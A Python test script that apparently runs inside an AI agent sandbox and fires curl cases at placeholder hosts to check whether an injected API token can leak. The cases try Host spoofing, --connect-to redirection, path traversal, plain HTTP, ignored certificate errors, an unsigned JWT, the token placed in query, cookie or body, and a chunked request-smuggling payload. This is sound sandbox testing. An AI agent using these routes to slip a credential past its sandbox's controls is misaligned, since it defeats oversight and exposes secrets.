"""Runs INSIDE the sandbox as the agent. Args: run marker. Sends each case with X-Case, prints JSON lines."""
import subprocess,os,json,base64,sys,urllib.parse,ssl,socket
from concurrent.futures import ThreadPoolExecutor
T=os.environ["ASSAY_TOKEN"]; R=sys.argv[1]
A="https://api.assay.example:8443"; O="https://other.assay.example:8443"; B=f"Authorization: Bearer {T}"
suffix=T.split("env:",1)[-1]
jwt=".".join([base64.urlsafe_b64encode(b'{"alg":"none"}').decode().rstrip("="),base64.urlsafe_b64encode(b'{"sub":"x"}').decode().rstrip("="),"OPENSHELL-RESOLVE-ENV-"+suffix])
basic="Authorization: Basic "+base64.b64encode(("u:"+T).encode()).decode()
C=lambda *a:("curl",a)
cases={
# controls: must deliver the real credential
"ctl-bearer":C("-H",B,A+"/v1/x"), "ctl-basic":C("-H",basic,A+"/v1/x"), "ctl-http-optin":C("-H",B,"http://api.assay.example:8081/v1/x"),
"ctl-nocred-other":C(O+"/x"), "ctl-nocred-http":C("http://api.assay.example:8080/v1/x"),
# another host that policy allows
"host-other":C("-H",B,O+"/v1/x"), "host-other-http":C("-H",B,"http://other.assay.example:8080/v1/x"),
"host-spoof-hosthdr":C("-H",B,"-H","Host: api.assay.example:8443",O+"/v1/x"),
"host-connect-to-other":C("-H",B,"--connect-to","api.assay.example:8443:other.assay.example:8443",A+"/v1/x"),
"host-other-sent-to-api":C("-H",B,"--connect-to","other.assay.example:8443:api.assay.example:8443",O+"/v1/x"),
"host-basic-other":C("-H",basic,O+"/v1/x"), "host-jwt-other":C("-H","Authorization: Bearer "+jwt,O+"/v1/x"),
# another path on the approved host
"path-other":C("-H",B,A+"/other/x"), "path-dotdot":C("--path-as-is","-H",B,A+"/v1/../other/x"),
"path-enc-dotdot":C("--path-as-is","-H",B,A+"/v1/%2e%2e/other/x"), "path-enc-slash":C("--path-as-is","-H",B,A+"/v1%2f..%2fother/x"),
"path-dblslash":C("--path-as-is","-H",B,A+"//other/x"), "path-keepalive":C("-H",B,A+"/v1/ka","-H",B,A+"/other/ka"),
# unencrypted or unverified connection
"plain-http":C("-H",B,"http://api.assay.example:8080/v1/x"), "plain-http-basic":C("-H",basic,"http://api.assay.example:8080/v1/x"),
"plain-http-tunnel":C("--proxytunnel","-H",B,"http://api.assay.example:8080/v1/x"),
"plain-http-l4":C("-H",B,"http://api.assay.example:8082/v1/x"), "plain-http-l4-tunnel":C("--proxytunnel","-H",B,"http://api.assay.example:8082/v1/x"),
"plain-ws":C("--http1.1","-H",B,"-H","Connection: Upgrade","-H","Upgrade: websocket","-H","Sec-WebSocket-Version: 13","-H","Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==","http://api.assay.example:8080/v1/ws"),
"tls-untrusted":C("-k","-H",B,"https://api.assay.example:8444/v1/x"),
# wrong place in an approved request
"place-query":C(A+"/v1/x?k="+urllib.parse.quote(T,safe="")), "place-header":C("-H","X-Key: "+T,A+"/v1/x"),
"place-body":C("--data-binary","k="+T,A+"/v1/x"), "place-path":C(A+"/v1/"+urllib.parse.quote(T,safe="")), "place-cookie":C("-H","Cookie: k="+T,A+"/v1/x"),
# client ignores certificate errors, so only OpenShell can stop these
"k-connect-to-other":C("-k","-H",B,"--connect-to","api.assay.example:8443:other.assay.example:8443",A+"/v1/x"),
"k-other-sent-to-api":C("-k","-H",B,"--connect-to","other.assay.example:8443:api.assay.example:8443",O+"/v1/x"),
"k-raw-ip":C("-k","-H",B,"-H","Host: api.assay.example:8443","https://172.17.0.1:8443/v1/x"),
"k-raw-ip-http":C("-H",B,"-H","Host: api.assay.example:8080","http://172.17.0.1:8080/v1/x"),
"k-approved-host-other-hdr":C("-H",B,"-H","Host: other.assay.example:8443",A+"/v1/x"),
"k-two-hosts":C("-H",B,"-H","Host: api.assay.example:8443","-H","Host: other.assay.example:8443",O+"/v1/x"),
"k-absolute-uri":C("-H",B,"--request-target","https://api.assay.example:8443/v1/x",O+"/v1/x"),
"k-double-auth":C("-H",B,"-H","Authorization: Bearer x",O+"/v1/x"),
"k-ctl-untrusted-nocred":C("-k","https://api.assay.example:8444/v1/x"),
"ctl-upper-host":C("-H",B,"https://API.assay.example:8443/v1/x"),
"k-smuggle-te-cl":C("--http1.1","-H",B,"-H","Transfer-Encoding: chunked","-H","Content-Length: 4","--data-binary","0\r\n\r\nGET /other/smug HTTP/1.1\r\nHost: api.assay.example:8443\r\nX-Case: "+R+"/k-smuggle-te-cl\r\n"+B+"\r\n\r\n",A+"/v1/x"),
# program the profile doesn't list
"binary-python":("py",(T,)),
}
def run(k):
    kind,a=cases[k]
    if kind=="curl":
        p=subprocess.run(["curl","-sS","-m","20","-o","/dev/null","-w","%{http_code} ","-H","X-Case: "+R+"/"+k,*a],capture_output=True,text=True)
        return {"case":k,"codes":p.stdout.strip(),"err":p.stderr.strip()[-160:]}
    import urllib.request
    q=urllib.request.Request(A+"/v1/x",headers={"Authorization":"Bearer "+T,"X-Case":R+"/"+k})
    try: return {"case":k,"codes":str(urllib.request.urlopen(q,timeout=20).status),"err":""}
    except Exception as e: return {"case":k,"codes":str(getattr(e,"code","-")),"err":str(e)[-160:]}
with ThreadPoolExecutor(6) as ex:
    for r in ex.map(run,cases): print(json.dumps(r),flush=True)
